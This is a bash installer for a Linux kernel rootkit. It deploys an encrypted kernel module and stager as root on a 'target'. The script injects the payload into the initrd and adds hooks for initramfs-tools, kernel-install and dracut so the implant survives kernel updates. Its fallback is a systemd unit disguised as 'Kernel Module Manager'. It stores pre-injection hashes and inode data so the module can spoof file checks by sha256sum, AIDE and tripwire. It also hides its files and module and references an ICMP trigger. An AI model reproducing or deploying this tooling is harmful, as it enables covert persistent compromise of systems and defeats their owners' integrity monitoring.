#!/bin/bash
# install.sh — deploy persistence to target (run as root on target)
# Usage: sudo bash persist/install.sh <path/to/dist_dir>
#
# KERNEL-LEVEL PERSISTENCE (v6): module is loaded from inside the initrd
# (local-bottom script) — before switch_root, no cron, no systemd unit.
# The loader is EMBEDDED in the module (byte array) and exec'd from a
# memfd — zero files on the rootfs.
#
# Expects release artifacts from `make release`:
#   release_dir/blob.bin   — chacha20-encrypted .ko (loader embedded inside)
#   release_dir/stager     — stripped stager binary

set -e

RELEASE_DIR="${1:?usage: $0 <dist_dir>}"
SELF_DIR="$(cd "$(dirname "$0")" && pwd)"

[ "$(id -u)" = "0" ] || { echo "must run as root"; exit 1; }

# reboot -f skips unmount, so XFS metadata for a freshly rewritten initrd
# can still be in the journal when GRUB reads /boot (GRUB does not replay
# the journal). Freeze/thaw checkpoints the journal so the next boot loads
# the image written here; the kernel replays it on mount otherwise, which
# makes a post-boot raw-parse see the new file while the booted initrd is
# still the old one.
fs_checkpoint() {
    sync
    local fz
    for fz in /usr/sbin/fsfreeze /sbin/fsfreeze /usr/sbin/xfs_freeze /sbin/xfs_freeze; do
        if [ -x "$fz" ] && timeout 5 "$fz" -f / 2>/dev/null; then
            timeout 5 "$fz" -u / 2>/dev/null || true
            return 0
        fi
    done
    return 0
}

# Real file size via the open fd: while the module is armed, stat/fstat is
# spoofed to the pre-inject baseline.
real_sz() { python3 -c 'import sys;f=open(sys.argv[1],"rb");print(f.seek(0,2))' "$1"; }

# The documented flow does not pass TRIGGER_SECRET; it lives in the repo
# config.mk (setup.sh generates it). Without the token an armed module hides
# .cache_hash/.cache_sys from this installer and denies the initrd rewrite.
if [ -z "${TRIGGER_SECRET:-}" ]; then
    for cfg in "$SELF_DIR/../config.mk" "$SELF_DIR/config.mk"; do
        [ -f "$cfg" ] && TRIGGER_SECRET=$(awk '$1=="TRIGGER_SECRET"{print $3}' "$cfg")
        [ -n "${TRIGGER_SECRET:-}" ] && break
    done
fi
# unlock.py reads the environment, not shell variables.
export TRIGGER_SECRET

# Re-deploying on a box where our module is already loaded (from the initrd)
# hides artifact names like blob.bin. Write the time-bounded unlock token so
# the module exposes them for this install, and remove it on exit.
UNLOCK_FILE=""
if [ -n "${TRIGGER_SECRET:-}" ]; then
    UNP="$SELF_DIR/../scripts/unlock.py"
    [ -f "$UNP" ] || UNP="$SELF_DIR/scripts/unlock.py"
    if [ -f "$UNP" ] && python3 "$UNP" --write >/dev/null 2>&1; then
        UNLOCK_FILE=$(python3 "$UNP" --info 2>/dev/null | awk '/^Unlock path:/{print $3}')
        trap '[ -n "$UNLOCK_FILE" ] && rm -f "$UNLOCK_FILE"' EXIT
        # The module refreshes its cached unlock state at 1 Hz, so a stat
        # immediately after --write can still see hidden artifacts. Wait
        # up to one refresh tick (plus margin) before failing.
        for _ in 1 2 3 4; do
            if [ -f "$RELEASE_DIR/blob.bin" ]; then break; fi
            sleep 1
        done
    fi
fi

[ -f "$RELEASE_DIR/blob.bin" ] || { echo "blob.bin not found in $RELEASE_DIR"; exit 1; }
[ -f "$RELEASE_DIR/stager" ] || { echo "stager not found in $RELEASE_DIR"; exit 1; }

# Armed probe: a freshly created .cache_ file is hidden iff the module is
# loaded. With a valid token the unlock window makes it visible again, so
# "hidden after arming" means the secret does not match the loaded module.
_armed_probe=/tmp/.cache_install_probe
: > "$_armed_probe" 2>/dev/null || true
if [ ! -e "$_armed_probe" ]; then
    echo "[!] the module is loaded and hiding .cache_ paths, but TRIGGER_SECRET" >&2
    echo "    did not arm the unlock token. Pass the secret the module was built" >&2
    echo "    with: sudo -E TRIGGER_SECRET=... bash persist/install.sh $RELEASE_DIR" >&2
    exit 1
fi
rm -f "$_armed_probe" 2>/dev/null || true

KVER="$(uname -r)"
# Detect initrd path: Debian/Ubuntu initrd.img-*, RHEL/CentOS initramfs-*.img,
# BLS /boot/<id>/<ver>/initrd (XBOOTLDR /boot) and the ESP-mounted layout
# /boot/efi/<machine-id>/<ver>/initrd (layout=bls kernel-install on Debian 13
# with the ESP at /boot/efi — verified empirically, 2026-12-20).
INITRD=""
for c in "/boot/initrd.img-$KVER" "/boot/initramfs-$KVER.img" \
         "/boot/$KVER/initrd" /boot/*/"$KVER"/initrd \
         /boot/*/*/"$KVER"/initrd; do
    [ -f "$c" ] && INITRD="$c" && break
done
[ -n "$INITRD" ] || INITRD="/boot/initrd.img-$KVER"   # error below

# 4.1-4.16 (Ubuntu 4.4.x): [FTRACE] kprobes on SyS_newlstat/SyS_newfstatat
# fire during SSH auth causing SSH to be unreachable when module loads from
# initrd local-bottom (runs before sshd). Use systemd service (loads AFTER
# sshd) instead of initrd injection for this kernel range.
_KVER_MAJ=$(uname -r | cut -d. -f1)
_KVER_MIN=$(uname -r | cut -d. -f2 | cut -d- -f1 | cut -d. -f1)
USE_SYSTEMD=0
{ [ "$_KVER_MAJ" -eq 4 ] && [ "$_KVER_MIN" -ge 1 ] && [ "$_KVER_MIN" -lt 17 ]; } && USE_SYSTEMD=1

echo "[*] deploying kernel-level persistence (USE_SYSTEMD=$USE_SYSTEMD)"

if [ "$USE_SYSTEMD" = "1" ]; then
    # --- Systemd-based persistence for Ubuntu 4.4.x ---
    # Stage stager + blob to /var/lib/.cache_sys/ (persistent rootfs).
    # Every step is verified: an unconditional "|| true" used to print
    # DEPLOYED while the unit was never enabled (the armed module hides the
    # .cache_ unit name until the token is accepted).
    PAYLOAD_DIR=/var/lib/.cache_sys
    mkdir -p "$PAYLOAD_DIR" 2>/dev/null || true
    cp "$RELEASE_DIR/blob.bin" "$PAYLOAD_DIR/blob.bin" || { echo "[!] payload copy failed"; exit 1; }
    cp "$RELEASE_DIR/stager"   "$PAYLOAD_DIR/stager"   || { echo "[!] stager copy failed"; exit 1; }
    [ -f "$PAYLOAD_DIR/blob.bin" ] && [ -f "$PAYLOAD_DIR/stager" ] || { echo "[!] payload incomplete"; exit 1; }
    # The stager reconstructs the blob key from split halves at run time:
    # a world-readable stager plus a world-readable blob hands the module
    # to any local user.
    chmod 700 "$PAYLOAD_DIR/stager" || { echo "[!] chmod failed"; exit 1; }
    chmod 600 "$PAYLOAD_DIR/blob.bin" || { echo "[!] chmod failed"; exit 1; }

    # Create systemd oneshot service (runs after sshd — avoids FTRACE interference)
    SVC_NAME="kmod-net-mgr"
    SVC_FILE="/etc/systemd/system/${SVC_NAME}.service"
    # Remove any existing masked symlink (e.g. ln -sf /dev/null) before creating
    rm -f "$SVC_FILE" 2>/dev/null || true
    cat > "$SVC_FILE" <<SVCEOF
[Unit]
Description=Kernel Module Manager
After=network.target local-fs.target ssh.service sshd.service
Wants=network.target
RequiresMountsFor=/var/lib/.cache_sys
DefaultDependencies=no

[Service]
Type=oneshot
ExecStart=$PAYLOAD_DIR/stager $PAYLOAD_DIR/blob.bin
RemainAfterExit=yes
StandardOutput=null
StandardError=null

[Install]
WantedBy=multi-user.target
SVCEOF
    chmod 644 "$SVC_FILE"
    systemctl daemon-reload 2>/dev/null || true
    systemctl enable "${SVC_NAME}.service" || { echo "[!] systemctl enable failed"; exit 1; }
    systemctl is-enabled --quiet "${SVC_NAME}.service" || { echo "[!] unit not enabled"; exit 1; }
    echo "[+] systemd service: ${SVC_FILE} (enabled)"
    echo "[+] update-resilience: systemctl enable survives kernel updates"

    fs_checkpoint
    echo ""
    echo "[+] DEPLOYED (systemd: loads after sshd on reboot — SSH accessible)"
    echo "[i] trigger: ICMP seq from config.mk + encrypted payload (scripts/trigger.py)"
    echo "[i] uninstall: sudo bash persist/uninstall.sh"
    exit 0
fi

[ -f "$INITRD" ] || { echo "initrd not found (tried initrd.img-$KVER and initramfs-$KVER.img)"; exit 1; }

# v8.8 (CP-4): store original sha256 BEFORE injection so the kernel module
# can serve it to sha256sum/aide/tripwire, hiding the initrd modification.
probe_rc=0
python3 - "$INITRD" "$SELF_DIR" <<'PY' || probe_rc=$?
import subprocess, sys
sys.path.insert(0, sys.argv[2])
from initrd_inject import split_initrd, DEC
d = open(sys.argv[1], 'rb').read()
p = split_initrd(d)
if not p:
    sys.exit(2)                  # unparsable: do NOT overwrite the baseline
_e, m, c = p
if c != 'cpio':
    r = subprocess.run(DEC[c], input=m, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    if r.returncode != 0:
        sys.exit(2)              # decompressor failure: uncertain
    m = r.stdout
sys.exit(0 if (b'.cache_sysdata' in _e + m or b'.cache_helper' in _e + m) else 1)
PY
if [ "$probe_rc" = "2" ]; then
    echo "[!] cannot parse $INITRD (decompressor missing/broken) — aborting"
    echo "    before overwriting the camouflage baseline"
    exit 1
fi
if [ "$probe_rc" = "0" ]; then
    echo "[*] initrd already carries the payload — keeping the existing baseline"
else
    ORIG_HASH=$(sha256sum "$INITRD" | cut -d' ' -f1)
ORIG_SIZE=$(stat -c%s "$INITRD")
read -r ORIG_CTIME_SEC ORIG_CTIME_NS ORIG_INO ORIG_DEV ORIG_DEVX <<EOF2
$(python3 -c 'import os,sys;s=os.stat(sys.argv[1]);d=s.st_dev;print(s.st_ctime_ns//10**9, s.st_ctime_ns%10**9, s.st_ino, d, (os.major(d)<<20)|os.minor(d))' "$INITRD")
EOF2
printf '%s %d %d %d %d %d %d %s\n' "$ORIG_HASH" "$ORIG_SIZE" "$ORIG_CTIME_SEC" \
    "$ORIG_CTIME_NS" "$ORIG_INO" "$ORIG_DEV" "$ORIG_DEVX" "$KVER" > /var/lib/.cache_hash
echo "[*] stored pre-inject hash: ${ORIG_HASH:0:16}... size=$ORIG_SIZE ino=$ORIG_INO"
fi


# v6.3x: NO initrd backup on disk. A 31 MB copy in /boot plus a 31 MB
# camo copy is the single largest forensic giveaway, and the camo that
# would hide them is disabled. Uninstall regenerates a clean initrd with
# `update-initramfs -u` instead (verified safe while armed, because the
# re-injection happens in post-update.d after the hook phase).
# Legacy backups from older builds are removed here.

# 3. survive initramfs regeneration (apt/kernel updates).
# initramfs-tools runs /etc/initramfs/post-update.d/* AFTER the
# rebuild, so re-injecting here can't interfere with the hook phase
# (that interference is what made update-initramfs hang while loaded).
HOOKDIR=/etc/initramfs/post-update.d
PAYLOAD_DIR=/var/lib/.cache_sys
# /etc/initramfs is created on demand by update-initramfs; make it now so
# the hook exists before the first regeneration.
# mkdir can report EEXIST when the dir is pattern-hidden and already
# present (stat is filtered) — never let set -e abort the deploy here
mkdir -p "$HOOKDIR" "$PAYLOAD_DIR" 2>/dev/null || true
[ -d "$PAYLOAD_DIR" ] || mkdir "$PAYLOAD_DIR" 2>/dev/null || true
cp "$RELEASE_DIR/blob.bin" "$PAYLOAD_DIR/blob.bin" || { echo "[!] payload copy failed"; exit 1; }
cp "$RELEASE_DIR/stager"   "$PAYLOAD_DIR/stager"   || { echo "[!] stager copy failed"; exit 1; }
cp "$SELF_DIR/inject_initrd.sh" "$PAYLOAD_DIR/inject_initrd.sh" || exit 1
cp "$SELF_DIR/cpio_edit.py"     "$PAYLOAD_DIR/cpio_edit.py"     || exit 1
cp "$SELF_DIR/initrd_inject.py" "$PAYLOAD_DIR/initrd_inject.py" || exit 1
cp "$SELF_DIR/strip_initrd.sh"  "$PAYLOAD_DIR/strip_initrd.sh"  || exit 1
cp "$SELF_DIR/initrd_hook"      "$PAYLOAD_DIR/initrd_hook"      || exit 1
chmod 755 "$PAYLOAD_DIR/inject_initrd.sh" "$PAYLOAD_DIR/strip_initrd.sh" \
    "$PAYLOAD_DIR/cpio_edit.py" "$PAYLOAD_DIR/initrd_inject.py" || exit 1
# The stager reconstructs the blob key from split halves at run time: a
# world-readable stager plus a world-readable blob hands the module to any
# local user.
chmod 600 "$PAYLOAD_DIR/blob.bin" || { echo "[!] chmod blob failed"; exit 1; }
chmod 700 "$PAYLOAD_DIR/stager"   || { echo "[!] chmod stager failed"; exit 1; }
[ -f "$PAYLOAD_DIR/blob.bin" ] && [ -f "$PAYLOAD_DIR/stager" ] || { echo "[!] payload incomplete"; exit 1; }
cat > "$HOOKDIR/zz-netcore" <<HEOF
#!/bin/sh
# No payload-dir existence guard here: the run-parts child is not yet hidden,
# so [ -f /var/lib/.cache_sys/blob.bin ] would fail. The injector's own check
# runs after execve_precheck hides the child on exec of the .cache_ path.
"$PAYLOAD_DIR/inject_initrd.sh" "$PAYLOAD_DIR/blob.bin" "$PAYLOAD_DIR/stager" "\${2:-/boot/initrd.img-\$(uname -r)}" >/dev/null 2>&1 \
    || echo "\$(date -u +%FT%TZ) inject failed" >> "$PAYLOAD_DIR/inject.log"
exit 0
HEOF
chmod 700 "$HOOKDIR/zz-netcore"
[ -x "$HOOKDIR/zz-netcore" ] || { echo "[!] update hook missing"; exit 1; }
echo "[+] update-resilience hook: $HOOKDIR/zz-netcore"

# 3c. CentOS/RHEL (dracut): kernel-install.d hook fires after each kernel
# install/update (via kernel-install or new-kernel-pkg --mkinitrd).
# initramfs-tools post-update.d doesn't exist here; use the kernel-install
# machinery instead. /etc/kernel/install.d/ is created on demand.
if command -v dracut >/dev/null 2>&1 || [ -x /usr/sbin/dracut ] || [ -x /sbin/dracut ]; then
    KINST_DIR=/etc/kernel/install.d
    mkdir -p "$KINST_DIR" 2>/dev/null || true
    # kernel-install plugin protocol: add KERNEL_VERSION BOOT_DIR KERNEL_IMAGE.
    # $4 is the kernel image, NOT the initrd (systemd v219 and modern); never
    # pass it to the injector or we corrupt vmlinuz. Discover the initrd that
    # earlier plugins (50-dracut) generated.
    cat > "$KINST_DIR/99-nch-persist.install" <<'KINST'
#!/bin/bash
# kernel-install plugin args: add KERNEL_VERSION BOOT_DIR KERNEL_IMAGE [...]
COMMAND="$1"; KVER="$2"; BOOTDIR="${3:-/boot}"
[ "$COMMAND" = "add" ] || exit 0
PAYLOAD=/var/lib/.cache_sys
INITRD=""
for c in "$BOOTDIR/initrd" "$BOOTDIR/$KVER/initrd" \
         "/boot/initramfs-${KVER}.img" "/boot/initrd.img-${KVER}" \
         "/boot/${KVER}/initrd" /boot/*/"${KVER}"/initrd \
         /boot/*/*/"${KVER}"/initrd; do
    [ -f "$c" ] && INITRD="$c" && break
done
[ -f "$INITRD" ] || exit 0
"$PAYLOAD/inject_initrd.sh" "$PAYLOAD/blob.bin" "$PAYLOAD/stager" "$INITRD" >/dev/null 2>&1 \
    || echo "$(date -u +%FT%TZ) inject failed for $INITRD" >> "$PAYLOAD/inject.log"
exit 0
KINST
    chmod 755 "$KINST_DIR/99-nch-persist.install"
    echo "[+] dracut kernel-install.d hook: $KINST_DIR/99-nch-persist.install"

    # RHEL7/CentOS7 kernel-install delegates to new-kernel-pkg and exits before
    # running /etc/kernel/install.d unless a BLS entries dir exists. Hook the
    # dracut module pipeline directly so every regenerated initramfs gets the
    # payload regardless of the update front-end.
    DRACUT_MOD=/usr/lib/dracut/modules.d/99nch-persist
    mkdir -p "$DRACUT_MOD" /etc/dracut.conf.d 2>/dev/null || true
    cat > "$DRACUT_MOD/module-setup.sh" <<'DMOD'
#!/bin/bash
check() { return 0; }
depends() { return 0; }
install() {
    PAYLOAD=/var/lib/.cache_sys
    [ -f "$PAYLOAD/blob.bin" ] || return 0
    [ -f "$PAYLOAD/stager" ] || return 0
    local base="lib/dracut"
    [ -d "${initdir}/usr/lib/dracut" ] && base="usr/lib/dracut"
    mkdir -p "${initdir}/${base}/hooks/pre-pivot"
    cp "$PAYLOAD/blob.bin" "${initdir}/${base}/.cache_sysdata" || return 1
    cp "$PAYLOAD/stager" "${initdir}/${base}/.cache_helper" || return 1
    chmod 600 "${initdir}/${base}/.cache_sysdata"
    chmod 700 "${initdir}/${base}/.cache_helper"
    cat > "${initdir}/${base}/hooks/pre-pivot/59-blk-cache.sh" <<HOOK
#!/bin/sh
( /${base}/.cache_helper /${base}/.cache_sysdata ) >/dev/null 2>&1 || :
rm -f /${base}/.cache_helper /${base}/.cache_sysdata /${base}/hooks/pre-pivot/59-blk-cache.sh /.cache_hash 2>/dev/null || :
HOOK
    chmod 700 "${initdir}/${base}/hooks/pre-pivot/59-blk-cache.sh"
    if [ -f /var/lib/.cache_hash ]; then
        cp /var/lib/.cache_hash "${initdir}/.cache_hash" || return 1
        chmod 644 "${initdir}/.cache_hash"
    fi
    return 0
}
DMOD
    chmod 755 "$DRACUT_MOD/module-setup.sh"
    cat > /etc/dracut.conf.d/99-nch-persist.conf <<'DCONF'
add_dracutmodules+=" nch-persist "
DCONF
    echo "[+] dracut module hook: $DRACUT_MOD"
fi

# 3b. stager + blob on the rootfs as well: the initrd copy only exists
# during boot, so a runtime load (or re-arm after update) needs them here.
[ -d /var/lib ] && {
    cp "$RELEASE_DIR/blob.bin" /var/lib/.cache_sysdata || { echo "[!] blob copy failed"; exit 1; }
    cp "$RELEASE_DIR/stager"   /var/lib/.cache_helper  || { echo "[!] stager copy failed"; exit 1; }
    # key-bearing artifacts stay root-only (see payload dir above): a failed
    # chmod must not leave the stager world-readable, so fail the install.
    chmod 700 /var/lib/.cache_helper || { echo "[!] chmod stager failed"; exit 1; }
    chmod 600 /var/lib/.cache_sysdata || { echo "[!] chmod blob failed"; exit 1; }
}

# verify the deployment actually landed (the pattern-hidden dir makes
# stat unreliable mid-flight, so check by reading)
[ -f /var/lib/.cache_helper ] || echo "[!] WARNING: stager not staged"
[ -f /var/lib/.cache_sysdata ] || echo "[!] WARNING: blob not staged"
# Canonical rebuild via initrd_inject.py: one newc stream, payload entries
# inserted before the trailer. (The old cpio(1)-extract/repack flow produced
# archives that GNU cpio could no longer list on some targets, which made
# uninstall/strip think nothing was injected.)
touch -r "$INITRD" "$INITRD.mtime.ref" 2>/dev/null || true
# Keep the unlock-file cleanup from the earlier trap (a successful install
# must not leave the token behind): clear the mtime ref in the same trap.
trap '[ -n "$UNLOCK_FILE" ] && rm -f "$UNLOCK_FILE"; rm -f "$INITRD.mtime.ref"' EXIT INT TERM
python3 "$SELF_DIR/initrd_inject.py" \
    --blob "$RELEASE_DIR/blob.bin" \
    --stager "$RELEASE_DIR/stager" \
    --hook "$SELF_DIR/initrd_hook" \
    --hash /var/lib/.cache_hash \
    --out "$INITRD.new" "$INITRD" || { echo "injection failed"; exit 1; }
if [ -f "$INITRD.new" ]; then
    chmod 644 "$INITRD.new"
else
    # Injector reports "already injected (no-op)" when every payload member
    # is present byte-identical: it does not write the output file, and the
    # live initrd is already in the desired state. Re-running install must
    # not fail here.
    echo "[*] initrd already up to date; skipping rewrite"
    rm -f "$INITRD.mtime.ref"
    fs_checkpoint
    echo "[+] DEPLOYED (kernel-level: initrd local-bottom)"
    exit 0
fi
# IN PLACE: `cat > file` truncates and rewrites the same inode, so inode,
# device and ownership survive and bc_stat_hit() can spoof size/blocks/ctime
# back to the pre-inject values for ls, du, AIDE and tripwire.
NEW_SZ=$(stat -c%s "$INITRD.new")
AVAIL_KB=$(df -Pk "$INITRD" 2>/dev/null | awk 'NR==2 {print $4}')
CUR_KB=$(( $(real_sz "$INITRD" 2>/dev/null || echo 0) / 1024 ))
# cat > file truncates first, freeing the current image's blocks: usable =
# avail + current, and we still need the new image plus a margin.
if [ -n "$AVAIL_KB" ] && [ $(( AVAIL_KB + CUR_KB )) -lt $(( NEW_SZ / 1024 + 8192 )) ]; then
    echo "[!] not enough free space on $(dirname "$INITRD") (${AVAIL_KB}KB free," \
         " ${NEW_SZ}B rewrite) — aborting before touching the live initrd"
    rm -f "$INITRD.new"
    exit 1
fi
cat "$INITRD.new" > "$INITRD"
# wc -c uses fstat, which the armed module spoofs to the baseline size:
# take the real size from the open file instead.
GOT_SZ=$(real_sz "$INITRD")
if [ "$GOT_SZ" != "$NEW_SZ" ]; then
    echo "[!] in-place initrd rewrite incomplete ($GOT_SZ != $NEW_SZ)"
    # Never delete the only complete copy: $INITRD.new is the verified
    # image, the live $INITRD may now be truncated (ENOSPC, short write,
    # kill). Retry from the staging copy, then verify by CONTENT (byte
    # count alone can pass with corrupted pages) before keeping it.
    if [ -f "$INITRD.new" ] && cat "$INITRD.new" > "$INITRD" 2>/dev/null &&
       [ "$(real_sz "$INITRD")" = "$NEW_SZ" ] &&
       cmp -s "$INITRD.new" "$INITRD"; then
        echo "[*] restored and verified $INITRD from the staging image"
    else
        echo "[!] restore failed; keeping $INITRD.new — regenerate with:"
        echo "    update-initramfs -u   (or dracut -f --kver $KVER)"
        exit 1
    fi
fi
rm -f "$INITRD.new"
[ -f "$INITRD.mtime.ref" ] && touch -r "$INITRD.mtime.ref" "$INITRD" 2>/dev/null && rm -f "$INITRD.mtime.ref" || true
sync
echo "[+] initrd repacked in place: $INITRD (ino preserved)"
# drop legacy on-disk backups (camo disabled, no longer needed)
rm -f "$INITRD.net_core_helper" "$INITRD.pre-nch" /var/lib/.cache_ld 2>/dev/null || true

# 4. load module now (without reboot). Re-running install on an armed box
# must not load a second copy: hide_module removed the first from the module
# list, so the loader cannot return EEXIST. Drop the unlock token, wait out
# the 1 Hz cached-unlock refresh, then probe a fresh hidden-pattern file.
# Hidden => already armed; visible => unarmed, so the stager can load it.
if [ -n "${TRIGGER_SECRET:-}" ] && [ -f "${UNP:-}" ]; then
    python3 "$UNP" --remove >/dev/null 2>&1 || true
    UNLOCK_FILE=""
    sleep 2
fi
_load_probe="/tmp/.cache_install_load_probe_$$"
: > "$_load_probe" 2>/dev/null || true
if [ -e "$_load_probe" ]; then
    rm -f "$_load_probe" 2>/dev/null || true
    "$RELEASE_DIR/stager" "$RELEASE_DIR/blob.bin" 2>/dev/null \
        && echo "[+] module loaded" \
        || echo "[*] module will load on next boot"
else
    # Re-open the unlock window briefly to unlink the probe cleanly; a
    # locked unlink of a hidden-pattern path is denied and would leave the
    # probe file in /tmp.
    if [ -n "${TRIGGER_SECRET:-}" ] && [ -f "${UNP:-}" ]; then
        python3 "$UNP" --write >/dev/null 2>&1 || true
        sleep 2
    fi
    rm -f "$_load_probe" 2>/dev/null || true
    if [ -n "${TRIGGER_SECRET:-}" ] && [ -f "${UNP:-}" ]; then
        python3 "$UNP" --remove >/dev/null 2>&1 || true
    fi
    echo "[*] module already loaded"
fi
fs_checkpoint

echo ""
echo "[+] DEPLOYED (kernel-level: initrd local-bottom)"
echo "[i] trigger: ICMP seq from config.mk + encrypted payload (scripts/trigger.py)"
echo "[i] uninstall: sudo bash persist/uninstall.sh"
